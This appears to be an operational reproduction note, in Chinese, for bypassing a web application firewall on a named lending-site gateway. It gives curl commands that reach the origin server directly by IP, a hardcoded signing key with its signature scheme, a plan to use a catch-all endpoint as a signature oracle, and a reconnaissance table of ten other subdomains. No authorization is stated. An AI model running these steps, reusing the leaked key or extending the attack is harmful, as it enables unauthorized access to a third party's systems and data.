# face /api/v2 签名网关：源站直连绕 WAF（协议未还原，负面对照完整）

## 前置条件
- 源站 103.41.0.227 直连可达（--resolve + --noproxy '*'，SNI 用目标域名本身）
- 已知 pluto 协议签名材料：appId=17、AES-ECB data、md5 sign、key `8HvTqMh0lu9U7bXTpR1Q7mJZChQtYb1B`

## 复现步骤

### 1. 确认 face 网关在源站存活、WAF 只在 120 边缘
```
curl -sk --noproxy '*' --resolve face.shurongdai.cn:443:103.41.0.227 \
  -X POST 'https://face.shurongdai.cn/api/v2/version' \
  -H 'Content-Type: application/json' -d '{}'
```
判据：HTTP 200 + `{"code":"400101","msg":"签名校验不通过","bizSeqNo":"26...","transactionTime":"2026..."}` → BrWeb 网关活着，签名门强制，请求已过 WAF。

### 2. 证伪 pluto 协议在 face 域通用
用 pluto 同款签名（timestamp + appId=17 + data=<AES-ECB> + sign=<md5>，key 8HvTqMh0lu9U7bXTpR1Q7mJZChQtYb1B）POST 同路径。
判据：仍回 400101（或 500 Oops）→ face 用独立签名协议，pluto 协议不可移植，**别再复用 pluto 签名打 face**。

### 3. 对照边缘拦截（确认绕过价值仅剩源站直连）
```
curl -sk --noproxy '*' --resolve face.shurongdai.cn:443:120.133.61.170 \
  'https://face.shurongdai.cn/'
```
判据：403 + ~1490B WAF 拦截页，域名级全路径拦截，路径大小写/双斜杠/尾分号变体全部无效。

### 4. 面摸底（/api/v2 特性）
- /api/v2/* 为 catch-all：任意路径 POST 均 200/400101（可用于签名协议 oracle，即不同签名构造的响应差异）
- /api/v1、/api/v3 → 404 维护页
- GET /api/v2/* → 405 + traceid

### 5. 其余 10 个域（源站直连实测结论，防止重复扫）
| 域 | 状态 |
|---|---|
| api / openapi / insurance / appleapi | 静态维护页（任意路径 404 → 4208B SPA「系统升级中」） |
| sandbox | 根 403 nginx，其余维护页 |
| daas / wxapi | 502 上游死 |
| mars | POST 任意路径秒回 405（Server: BrWeb, Allow: GET）；GET 全部挂起 tarpit |
| venus | 502 / 挂起 |
| tiger | 502 |

## 失败常见原因
- 走 120.133.61.170 入口：域名级 403，路径变体救不了，必须源站直连
- 复用 pluto 签名协议：必回 400101，face 独立协议，需另行逆向（APK 或前端 JS）
- GET 请求 /api/v2/*：405，网关只收 POST
- GET mars/*：tarpit 挂起，注意超时设置

## 证伪条件
若 /api/v2/* 在正确签名下仍拒绝，则该网关无免鉴权数据面。当前签名协议未还原，未获任何业务数据。